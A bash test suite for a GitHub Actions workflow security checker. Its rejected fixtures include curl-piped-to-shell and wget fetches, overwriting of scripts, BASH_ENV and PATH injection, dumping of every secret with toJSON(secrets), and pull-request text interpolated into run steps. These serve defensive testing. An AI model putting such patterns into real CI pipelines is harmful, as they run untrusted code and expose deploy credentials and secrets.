#!/usr/bin/env bash
# Behaviour tests for check-workflow-security.py: the real workflows pass and each way of letting
# the OIDC token, an unpinned action or an unlocked install reach the deploy path is rejected.
set -u
here="$(cd "$(dirname "$0")" && pwd)"
check="$here/check-workflow-security.py"
root="$here/.."
fails=0
work="$(mktemp -d)"
trap 'rm -rf "$work"' EXIT

expect() { # name, want-exit, got-exit
  if [ "$2" = "$3" ]; then echo "ok   $1"; else echo "FAIL $1 (want exit $2, got $3)"; fails=$((fails + 1)); fi
}

sha=0123456789abcdef0123456789abcdef01234567

# The deploy job's live check, in the order it must run: the invalidation wait, a sparse checkout of
# the run's own commit into a folder of its own, then directly after it the script from that folder
# with every credential cleared. Each live case changes one part.
inval='      - run: aws cloudfront wait invalidation-completed --distribution-id D --id I'
checkout="      - uses: actions/checkout@$sha
        with:
          persist-credentials: false
          path: live-check
          sparse-checkout: scripts/live-check.py
          sparse-checkout-cone-mode: false"
cleared="env -u AWS_ACCESS_KEY_ID -u AWS_SECRET_ACCESS_KEY -u AWS_SESSION_TOKEN -u AWS_PROFILE -u ACTIONS_ID_TOKEN_REQUEST_TOKEN -u ACTIONS_ID_TOKEN_REQUEST_URL"
livestep="      - run: $cleared python3 -I live-check/scripts/live-check.py"
live="$inval
$checkout
$livestep"

# A workflow that satisfies every rule; each case below changes one thing.
write() { # name, build-job extra yaml, deploy-job extra yaml, top-level extra
  cat >"$work/$1.yml" <<YAML
on: push
permissions:
  contents: read
$4
jobs:
  build:
    runs-on: ubuntu-latest
$2
    steps:
      - uses: actions/checkout@$sha
      - run: npm ci --ignore-scripts
      - uses: actions/upload-artifact@$sha
        with:
          name: site
          path: dist
  deploy:
    needs: [build]
    runs-on: ubuntu-latest
    permissions:
      contents: read
      id-token: write
    steps:
      - uses: actions/download-artifact@$sha
        with:
          name: site
          path: site
${LIVE-$live}
$3
YAML
}

# A deploy job whose live check part is replaced by $2 (yaml steps).
live_case() { # name, steps
  LIVE="$2" write "$1" "" "" ""
}
reject_live() { # name, steps
  live_case "$1" "$2"
  "$check" --require-deploy "$work/$1.yml" >/dev/null 2>&1; expect "$1 is rejected" 1 $?
}

reject() { # name, build extra, deploy extra, top extra
  write "$1" "$2" "$3" "$4"
  "$check" --require-deploy "$work/$1.yml" >/dev/null 2>&1; expect "$1 is rejected" 1 $?
}

write clean "" "" ""
"$check" --require-deploy "$work/clean.yml" >/dev/null 2>&1; expect "a conforming workflow passes" 0 $?

reject build-id-token '    permissions:
      id-token: write' "" ""
reject build-write-all '    permissions: write-all' "" ""
# Conforming in every other way, so only the workflow-level rule can reject it.
reject top-id-token "" "" "  id-token: write"
reject deploy-installs "" '      - run: npm ci --ignore-scripts' ""
reject deploy-npx "" '      - run: npx wrangler deploy' ""
reject deploy-delete "" '      - run: aws s3 sync site s3://b --delete' ""
# A prune that leaves the hashed-asset prefix alone is what ADR-0011 asks for.
write deploy-prune-scoped "" '      - run: aws s3 sync site s3://b --exclude "_astro/*" --delete' ""
"$check" --require-deploy "$work/deploy-prune-scoped.yml" >/dev/null 2>&1; expect "a --delete that excludes _astro/* passes" 0 $?
reject deploy-delete-other-exclude "" '      - run: aws s3 sync site s3://b --exclude "*.map" --delete' ""
reject deploy-rm "" '      - run: aws s3 rm s3://b/_astro --recursive' ""
reject deploy-mise "" "      - uses: jdx/mise-action@$sha" ""
# The post-deploy live check (ADR-0018): it runs after the invalidation wait from a pinned sparse
# checkout of the run's own commit, with every AWS and OIDC credential cleared, installing nothing.
reject_live live-missing ""
for name in AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY AWS_SESSION_TOKEN AWS_PROFILE ACTIONS_ID_TOKEN_REQUEST_TOKEN ACTIONS_ID_TOKEN_REQUEST_URL; do
  reject_live "live-keeps-$name" "$inval
$checkout
${livestep//-u $name/}"
done
reject_live live-no-env "$inval
$checkout
      - run: python3 -I scripts/live-check.py"
reject_live live-step-env "$livestep
        env:
          AWS_ACCESS_KEY_ID: \${{ secrets.KEY }}"
reject_live live-step-env-session "$inval
$checkout
$livestep
        env:
          AWS_SESSION_TOKEN: x"
reject_live live-continue-on-error "$inval
$checkout
$livestep
        continue-on-error: true"
reject_live live-installs "$inval
$checkout
      - run: pip install requests && $cleared python3 -I scripts/live-check.py"
reject_live live-npm "$inval
$checkout
      - run: npm ci --ignore-scripts && $cleared python3 -I scripts/live-check.py"
reject_live live-curl-script "$inval
      - run: curl -fsSL https://example.test/live-check.py -o scripts/live-check.py && $cleared python3 -I scripts/live-check.py"
reject_live live-curl-with-checkout "$inval
$checkout
      - run: curl -fsSL https://example.test/live-check.py -o scripts/live-check.py && $cleared python3 -I scripts/live-check.py"
reject_live live-no-checkout "$inval
$livestep"
reject_live live-before-wait "$checkout
$livestep
$inval"
reject_live live-checkout-unpinned "$inval
${checkout//actions\/checkout@$sha/actions\/checkout@v7}
$livestep"
reject_live live-checkout-full "$inval
${checkout//sparse-checkout: scripts\/live-check.py/sparse-checkout: apps}
$livestep"
reject_live live-checkout-ref "$inval
${checkout/persist-credentials: false/persist-credentials: false
          ref: main}
$livestep"
reject_live live-checkout-other-repo "$inval
${checkout/persist-credentials: false/persist-credentials: false
          repository: someone/else}
$livestep"
reject_live live-checkout-token "$inval
${checkout/persist-credentials: false/persist-credentials: true}
$livestep"
# Nothing runs between the checkout and the check, so no step can replace the script, with or
# without a fetch tool or the script's name.
for case in 'untar|tar -xf site/lc.tar -C live-check/scripts' 'copy|cp -r site/scripts live-check' 'untar-root|tar -xf site/lc.tar' 'echo|echo true'; do
  reject_live "live-gap-${case%%|*}" "$inval
$checkout
      - run: ${case#*|}
$livestep"
done
# The checkout goes into a folder of its own, and the check runs the script from that folder.
reject_live live-checkout-no-path "$inval
${checkout//          path: live-check
/}
$livestep"
reject_live live-checkout-root "$inval
${checkout//path: live-check/path: .}
$livestep"
reject_live live-checkout-parent "$inval
${checkout//path: live-check/path: ../x}
$livestep"
reject_live live-runs-other-copy "$inval
$checkout
      - run: $cleared python3 -I scripts/live-check.py"
# The step is that one command and nothing else: the path is the checkout's own, not one that merely
# ends in it, and no command runs before or after it in the same step.
reject_live live-runs-artifact-copy "$inval
$checkout
      - run: $cleared python3 -I site/live-check/scripts/live-check.py"
reject_live live-copies-first "$inval
$checkout
      - run: |
          cp site/x.py live-check/scripts/live-check.py
          $cleared python3 -I live-check/scripts/live-check.py"
for case in 'then|; sh site/x.sh' 'and|&& sh site/x.sh' 'subshell|$(sh site/x.sh)' 'redirect|> live-check/scripts/live-check.py'; do
  reject_live "live-tail-${case%%|*}" "$inval
$checkout
      - run: '$cleared python3 -I live-check/scripts/live-check.py ${case#*|}'"
done
# The check's own options are allowed, in a folded run: block like the deploy job's.
live_case live-folded "$inval
$checkout
      - run: |
          env -u AWS_ACCESS_KEY_ID -u AWS_SECRET_ACCESS_KEY -u AWS_SESSION_TOKEN -u AWS_PROFILE \\
            -u ACTIONS_ID_TOKEN_REQUEST_TOKEN -u ACTIONS_ID_TOKEN_REQUEST_URL \\
            python3 -I live-check/scripts/live-check.py --expect-html site/index.html --domain example.test"
"$check" --require-deploy "$work/live-folded.yml" >/dev/null 2>&1; expect "a folded live check run with its options passes" 0 $?
# Keys on the step that change where or how it runs, or whether it counts.
for case in 'working-directory|working-directory: site' 'shell|shell: python {0}' 'if|if: false' 'env-path|env:
          PATH: site/bin' 'env-bash|env:
          BASH_ENV: site/x.sh'; do
  reject_live "live-step-${case%%|*}" "$inval
$checkout
$livestep
        ${case#*|}"
done
# A default working directory or shell, on the deploy job or the workflow, reaches the step too.
for key in 'working-directory: site' 'shell: python {0}'; do
  write "live-job-defaults-${key%%:*}" "" "" ""
  awk -v k="$key" '{print} /^  deploy:/{print "    defaults:"; print "      run:"; print "        " k}' "$work/live-job-defaults-${key%%:*}.yml" >"$work/live-job-defaults2-${key%%:*}.yml"
  "$check" --require-deploy "$work/live-job-defaults2-${key%%:*}.yml" >/dev/null 2>&1; expect "a deploy job defaults.run ${key%%:*} is rejected" 1 $?
  reject "live-top-defaults-${key%%:*}" "" "" "defaults:
  run:
    $key"
done
# The checkout carries only the keys that pin it to the run's commit, without a token, in its folder.
for case in 'token|token: x' 'ssh-key|ssh-key: x' 'submodules|submodules: true' 'server|github-server-url: https://example.test'; do
  reject_live "live-checkout-with-${case%%|*}" "$inval
${checkout/persist-credentials: false/persist-credentials: false
          ${case#*|}}
$livestep"
done
for case in 'if|if: false' 'continue-on-error|continue-on-error: true'; do
  reject_live "live-checkout-step-${case%%|*}" "$inval
$checkout
        ${case#*|}
$livestep"
done
# No step sets the environment or PATH later steps run with.
for case in 'env|echo BASH_ENV=site/x.sh >> $GITHUB_ENV' 'path|echo site/bin >> $GITHUB_PATH'; do
  reject_live "live-writes-github-${case%%|*}" "      - run: ${case#*|}
$live"
done
# Defence in depth: no step of the deploy job fetches code, even before the checkout.
reject_live live-earlier-fetch "$inval
      - run: wget -q -O- https://example.test/lc.tar | tar -x -C live-check
$checkout
$livestep"
reject_live live-earlier-git-fetch "$inval
      - run: git fetch origin other && git checkout FETCH_HEAD -- scripts
$checkout
$livestep"
# The artifact lands in a folder of its own, never over the workspace root or the live check folder.
for case in 'dot|.' 'dot-slash|./' 'checkout|live-check' 'checkout-sub|live-check/scripts' 'climbs|site/../live-check' 'parent|..' 'absolute|/home/runner/work' 'expr|${{ github.workspace }}'; do
  write "artifact-${case%%|*}" "" "" ""
  sed -i.bak "/download-artifact/,/path: site/ s#path: site#path: ${case#*|}#" "$work/artifact-${case%%|*}.yml"
  "$check" --require-deploy "$work/artifact-${case%%|*}.yml" >/dev/null 2>&1; expect "a deploy artifact path of ${case%%|*} is rejected" 1 $?
done
write artifact-no-path "" "" ""
sed -i.bak '/path: site/d' "$work/artifact-no-path.yml"
"$check" --require-deploy "$work/artifact-no-path.yml" >/dev/null 2>&1; expect "a deploy artifact without a path (the workspace root) is rejected" 1 $?
write live-job-env "" "" ""
awk '{print} /^  deploy:/{print "    env:"; print "      AWS_SESSION_TOKEN: x"}' "$work/live-job-env.yml" >"$work/live-job-env2.yml"
"$check" --require-deploy "$work/live-job-env2.yml" >/dev/null 2>&1; expect "AWS credential in the deploy job env is rejected" 1 $?
# Job and workflow env reach the live check's shell: BASH_ENV or PATH there would run the artifact's
# code before the script, so only the allowed keys may be set.
for case in 'bash|BASH_ENV: site/x.sh' 'path|PATH: site/bin' 'other|SITE_BUCKET: b'; do
  write "live-job-env-${case%%|*}" "" "" ""
  awk -v k="${case#*|}" '{print} /^  deploy:/{print "    env:"; print "      " k}' "$work/live-job-env-${case%%|*}.yml" >"$work/live-job-env2-${case%%|*}.yml"
  "$check" --require-deploy "$work/live-job-env2-${case%%|*}.yml" >/dev/null 2>&1; expect "deploy job env ${case#*|} is rejected" 1 $?
done
write live-job-env-expr "" "" ""
awk '{print} /^  deploy:/{print "    env: ${{ fromJSON(vars.ENV) }}"}' "$work/live-job-env-expr.yml" >"$work/live-job-env2-expr.yml"
"$check" --require-deploy "$work/live-job-env2-expr.yml" >/dev/null 2>&1; expect "deploy job env from an expression is rejected" 1 $?
for case in 'path|PATH: site/bin' 'bash|BASH_ENV: site/x.sh' 'aws|AWS_PROFILE: x'; do
  reject "live-top-env-${case%%|*}" "" "" "env:
  ${case#*|}"
done
write live-top-env-mise "" "" "env:
  MISE_VERSION: 2026.11.14"
"$check" --require-deploy "$work/live-top-env-mise.yml" >/dev/null 2>&1; expect "a workflow env of MISE_VERSION passes" 0 $?
# A local action runs workspace code, the artifact's included, and can write GITHUB_ENV unchecked.
for case in 'site|./site/act' 'repo|./.github/actions/x'; do
  reject_live "live-local-action-${case%%|*}" "$inval
      - uses: ${case#*|}
$checkout
$livestep"
done
own_sha='          ref: ${{ github.sha }}'
live_case live-sha-ref "$inval
$checkout
$own_sha
$livestep"
grep -q 'ref: ${{ github.sha }}' "$work/live-sha-ref.yml"; expect "the sha-ref case names the run's sha" 0 $?
"$check" --require-deploy "$work/live-sha-ref.yml" >/dev/null 2>&1; expect "a checkout of the run's own sha passes" 0 $?
write deploy-no-token "" "" ""
sed -i.bak '/id-token: write/d' "$work/deploy-no-token.yml"
"$check" --require-deploy "$work/deploy-no-token.yml" >/dev/null 2>&1; expect "a deploy job without id-token is rejected" 1 $?
# The deploy job holds the OIDC token, so it runs only on a fresh GitHub-hosted machine named by a
# literal label: anything a repository variable or an expression can resolve could reach a runner
# that earlier jobs left files on.
deploy_runner() { # name, runs-on yaml value
  write "$1" "" "" ""
  sed -i.bak "/^  deploy:/,\$ s#runs-on: ubuntu-latest#runs-on: ${2//&/\\&}#" "$work/$1.yml"
}
deploy_runner runner-literal "ubuntu-24.04"
"$check" --require-deploy "$work/runner-literal.yml" >/dev/null 2>&1; expect "a literal ubuntu-24.04 deploy runner passes" 0 $?
for case in 'self-hosted|self-hosted' 'list|[self-hosted, linux]' 'variable|${{ vars.CI_RUNNER }}' 'fallback|${{ vars.CI_RUNNER || '"'"'ubuntu-latest'"'"' }}' 'ternary|${{ github.run_attempt != 1 && vars.CI_FALLBACK || '"'"'ubuntu-latest'"'"' }}' 'macos|macos-latest' 'group|ubuntu-latest-shared-runners' 'quoted-expr|"ubuntu-${{ vars.X }}"'; do
  deploy_runner "runner-${case%%|*}" "${case#*|}"
  "$check" --require-deploy "$work/runner-${case%%|*}.yml" >/dev/null 2>&1; expect "a deploy runs-on of ${case%%|*} is rejected" 1 $?
done
write runner-missing "" "" ""
sed -i.bak '/^  deploy:/,$ {/runs-on: ubuntu-latest/d;}' "$work/runner-missing.yml"
"$check" --require-deploy "$work/runner-missing.yml" >/dev/null 2>&1; expect "a deploy job without runs-on is rejected" 1 $?
# The PR text and branch name are attacker-controlled: they reach a run step only through env.
reject interpolated-body '' '      - run: echo "${{ github.event.pull_request.body }}"' ""
reject interpolated-head-ref '' '      - run: echo "${{ github.head_ref }}"' ""
reject interpolated-head-ref-event '' '      - run: echo "${{ github.event.pull_request.head.ref }}"' ""
reject interpolated-title '' '      - run: echo "${{ github.event.pull_request.title }}"' ""
write env-body "" "" ""
printf '  scan:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo "$B"\n        env:\n          B: ${{ github.event.pull_request.body }}\n' >>"$work/env-body.yml"
"$check" --require-deploy "$work/env-body.yml" >/dev/null 2>&1; expect "the PR body passed through env passes" 0 $?
reject unpinned-tag "" '      - uses: actions/cache@v4' ""
reject short-sha "" '      - uses: actions/cache@3d3c42e' ""
write unlocked-install "" "" ""
sed -i.bak 's/npm ci --ignore-scripts/npm ci/' "$work/unlocked-install.yml"
"$check" "$work/unlocked-install.yml" >/dev/null 2>&1; expect "npm ci with scripts on is rejected" 1 $?
# A fresh file with scripts off, so only the lockfile rule can reject it.
write unlocked-install2 "" "" ""
sed -i.bak 's/npm ci --ignore-scripts/npm install --ignore-scripts/' "$work/unlocked-install2.yml"
"$check" "$work/unlocked-install2.yml" >/dev/null 2>&1; expect "npm install outside the lockfile is rejected" 1 $?
# The deploy job must fetch the artifact it publishes: with the download step gone it has nothing
# to check against what a needed job uploads, and would publish whatever is on the runner.
write no-download "" '      - run: echo publish' ""
sed -i.bak '/download-artifact/,/path: site/d' "$work/no-download.yml"
"$check" --require-deploy "$work/no-download.yml" >/dev/null 2>&1; expect "a deploy job that does not download the artifact is rejected" 1 $?
write missing-artifact "" "" ""
sed -i.bak '/download-artifact/,$ s/name: site/name: other/' "$work/missing-artifact.yml"
"$check" --require-deploy "$work/missing-artifact.yml" >/dev/null 2>&1; expect "an artifact no needed job uploads is rejected" 1 $?
# A job-level `uses:` runs another workflow with this one's token scope and secrets.
reusable() { # name, uses value
  write "$1" "" "" ""
  printf '  reuse:\n    uses: %s\n' "$2" >>"$work/$1.yml"
}
reusable reusable-branch "someone/else/.github/workflows/x.yml@main"
"$check" --require-deploy "$work/reusable-branch.yml" >/dev/null 2>&1; expect "a reusable workflow pinned by branch is rejected" 1 $?
reusable reusable-short "someone/else/.github/workflows/x.yml@3d3c42e"
"$check" --require-deploy "$work/reusable-short.yml" >/dev/null 2>&1; expect "a reusable workflow pinned by short sha is rejected" 1 $?
reusable reusable-pinned "someone/else/.github/workflows/x.yml@$sha"
"$check" --require-deploy "$work/reusable-pinned.yml" >/dev/null 2>&1; expect "a reusable workflow pinned by full sha passes" 0 $?
reusable reusable-local "./.github/workflows/x.yml"
"$check" --require-deploy "$work/reusable-local.yml" >/dev/null 2>&1; expect "a local reusable workflow passes" 0 $?
# The denylist secret may sit only in a job that installs nothing, runs on a fresh GitHub-hosted
# machine, uses no action but checkout and download-artifact, runs only shell scripts and holds no
# OIDC token. Each case below breaks one of those and nothing else.
denylist_job() { # name, extra step yaml, extra job yaml, top-level env, runs-on
  write "$1" "" "" "$4"
  cat >>"$work/$1.yml" <<YAML
  scan:
    runs-on: ${5:-ubuntu-latest}
$3
    steps:
      - uses: actions/checkout@$sha
      - uses: actions/download-artifact@$sha
        with:
          name: cv-text
      - run: scripts/denylist-check.sh
        env:
          DENYLIST: \${{ secrets.DENYLIST }}
$2
YAML
}
denylist_rejects() { # name, description
  "$check" --require-deploy "$work/$1.yml" "$work/tasks.toml" >/dev/null 2>&1; expect "$2" 1 $?
}
cat >"$work/tasks.toml" <<'TOML'
[tasks."web:install"]
run = "npm ci --ignore-scripts"
[tasks."repo:denylist"]
run = "scripts/denylist-check.sh"
[tasks."web:build"]
run = "npm run build"
depends = ["web:install"]
[tasks."infra:validate"]
run = "terraform init -backend=false"
TOML
# Scripts a job runs are read next to the tasks file, the repo root.
mkdir -p "$work/scripts"
printf '#!/usr/bin/env bash\necho ok\n' >"$work/scripts/denylist-check.sh"
printf '#!/usr/bin/env -S uv run --script\nprint("ok")\n' >"$work/scripts/extract.py"
denylist_job denylist-clean "" "" ""
"$check" --require-deploy "$work/denylist-clean.yml" "$work/tasks.toml" >/dev/null 2>&1; expect "DENYLIST in a job that installs nothing passes" 0 $?
denylist_job denylist-web-install '      - run: mise run web:install' "" ""
denylist_rejects denylist-web-install "DENYLIST in a job running web:install is rejected"
denylist_job denylist-npm-ci '      - run: npm ci --ignore-scripts' "" ""
denylist_rejects denylist-npm-ci "DENYLIST in a job running npm ci is rejected"
denylist_job denylist-npx '      - run: npx something' "" ""
denylist_rejects denylist-npx "DENYLIST in a job running npx is rejected"
denylist_job denylist-task-depends '      - run: mise run web:build' "" ""
denylist_rejects denylist-task-depends "DENYLIST in a job whose mise task depends on an install is rejected"
denylist_job denylist-tf-init '      - run: mise run infra:validate' "" ""
denylist_rejects denylist-tf-init "DENYLIST in a job whose mise task runs terraform init is rejected"
# Rule: a fresh GitHub-hosted machine. The shared runner keeps whatever an earlier job left there.
denylist_job denylist-self-hosted "" "" "" "[self-hosted]"
denylist_rejects denylist-self-hosted "DENYLIST in a job on the self-hosted runner is rejected"
denylist_job denylist-runner-expr "" "" "" "\${{ vars.CI_RUNNER }}"
denylist_rejects denylist-runner-expr "DENYLIST in a job whose runner is an expression is rejected"
# Rule: no action but checkout and download-artifact.
denylist_job denylist-mise-action "      - uses: jdx/mise-action@$sha" "" ""
denylist_rejects denylist-mise-action "DENYLIST in a job using mise-action is rejected"
denylist_job denylist-setup "      - uses: actions/setup-python@$sha" "" ""
denylist_rejects denylist-setup "DENYLIST in a job using a setup-* action is rejected"
# Rule: no tool that fetches code on use, even one the install patterns above do not name.
denylist_job denylist-uv '      - run: uv run --script extract.py' "" ""
denylist_rejects denylist-uv "DENYLIST in a job running uv is rejected"
denylist_job denylist-mise-run '      - run: mise run repo:denylist' "" ""
denylist_rejects denylist-mise-run "DENYLIST in a job running a mise task is rejected"
denylist_job denylist-curl-pipe '      - run: curl -fsSL https://example.test/install.sh | sh' "" ""
denylist_rejects denylist-curl-pipe "DENYLIST in a job piping curl into a shell is rejected"
# Rule: a repo script run beside the secret is bash or sh; a `uv run` shebang fetches Python.
denylist_job denylist-shebang '      - run: scripts/extract.py site/cv.pdf' "" ""
denylist_rejects denylist-shebang "DENYLIST in a job running a uv-shebang script is rejected"
# Rule: no OIDC token. Only the deploy job may hold one, so only a deploy job holding DENYLIST
# shows that the DENYLIST rule, not the deploy-only rule, rejects it.
write denylist-deploy "" '      - run: scripts/denylist-check.sh
        env:
          DENYLIST: ${{ secrets.DENYLIST }}' ""
denylist_rejects denylist-deploy "DENYLIST in the deploy job, which holds id-token, is rejected"
# Rule: no workflow-level secret, by name or every secret at once.
denylist_job denylist-top-env "" "" "env:
  DENYLIST: \${{ secrets.DENYLIST }}"
denylist_rejects denylist-top-env "DENYLIST in the workflow env is rejected"
denylist_job denylist-top-tojson "" "" "env:
  ALL: \${{ toJSON(secrets) }}"
denylist_rejects denylist-top-tojson "every secret through toJSON(secrets) in the workflow env is rejected"
# Every secret at once reaches a job as surely as the name does. Each job below is fine for a job
# without the secret (self-hosted, a local reusable workflow), so only that reading rejects it.
write denylist-tojson "" "" ""
printf '  dump:\n    runs-on: [self-hosted]\n    steps:\n      - run: echo "$ALL" >/dev/null\n        env:\n          ALL: ${{ toJSON(secrets) }}\n' >>"$work/denylist-tojson.yml"
denylist_rejects denylist-tojson "toJSON(secrets) in a self-hosted job is rejected"
write denylist-index "" "" ""
printf "  dump:\n    runs-on: [self-hosted]\n    steps:\n      - run: echo \"\$X\" >/dev/null\n        env:\n          X: \${{ secrets[format('{0}', 'NAME')] }}\n" >>"$work/denylist-index.yml"
denylist_rejects denylist-index "an indexed secrets[...] lookup in a self-hosted job is rejected"
write denylist-lowercase "" "" ""
printf '  dump:\n    runs-on: [self-hosted]\n    steps:\n      - run: echo "$X" >/dev/null\n        env:\n          X: ${{ secrets.denylist }}\n' >>"$work/denylist-lowercase.yml"
denylist_rejects denylist-lowercase "the secret named in lower case in a self-hosted job is rejected"
# A local reusable workflow passes (above); with `secrets: inherit` it hands over every secret.
write denylist-inherit "" "" ""
printf '  reuse:\n    uses: ./.github/workflows/other.yml\n    secrets: inherit\n' >>"$work/denylist-inherit.yml"
denylist_rejects denylist-inherit "secrets: inherit on a reusable workflow is rejected"
# A job that names the secret it hands over is held to the DENYLIST rules instead.
write denylist-named-secret "" "" ""
printf '  reuse:\n    uses: ./.github/workflows/other.yml\n    secrets:\n      LIST: ${{ secrets.DENYLIST }}\n' >>"$work/denylist-named-secret.yml"
denylist_rejects denylist-named-secret "DENYLIST named for a reusable workflow is rejected"
printf 'on: push\njobs:\n  build:\n    runs-on: x\n    steps:\n      - run: npm ci --ignore-scripts\n        env:\n          DENYLIST: ${{ secrets.DENYLIST }}\n' >"$work/denylist-install-same-step.yml"
"$check" "$work/denylist-install-same-step.yml" >/dev/null 2>&1; expect "DENYLIST on the install step itself is rejected" 1 $?

printf 'on: push\njobs:\n  build:\n    runs-on: x\n    steps: []\n' >"$work/nodeploy.yml"
"$check" --require-deploy "$work/nodeploy.yml" >/dev/null 2>&1; expect "a missing deploy job is rejected when required" 1 $?
"$check" "$work/nodeploy.yml" >/dev/null 2>&1; expect "a missing deploy job is fine when not required" 0 $?
"$check" --forbid-deploy "$work/nodeploy.yml" >/dev/null 2>&1; expect "a workflow without a deploy job passes when one is forbidden" 0 $?
"$check" --forbid-deploy "$work/clean.yml" >/dev/null 2>&1; expect "a deploy job in a non-deploying workflow is rejected" 1 $?

cat >"$work/mise.toml" <<'TOML'
[tasks."web:install"]
run = "npm ci"
TOML
"$check" "$work/clean.yml" "$work/mise.toml" >/dev/null 2>&1; expect "a mise task installing with scripts on is rejected" 1 $?

"$check" --require-deploy "$root/.github/workflows/ci.yml" "$root/mise.toml"; expect "ci.yml passes" 0 $?
"$check" --forbid-deploy "$root/.github/workflows/github-config.yml" "$root/mise.toml"; expect "github-config.yml passes" 0 $?

exit "$fails"
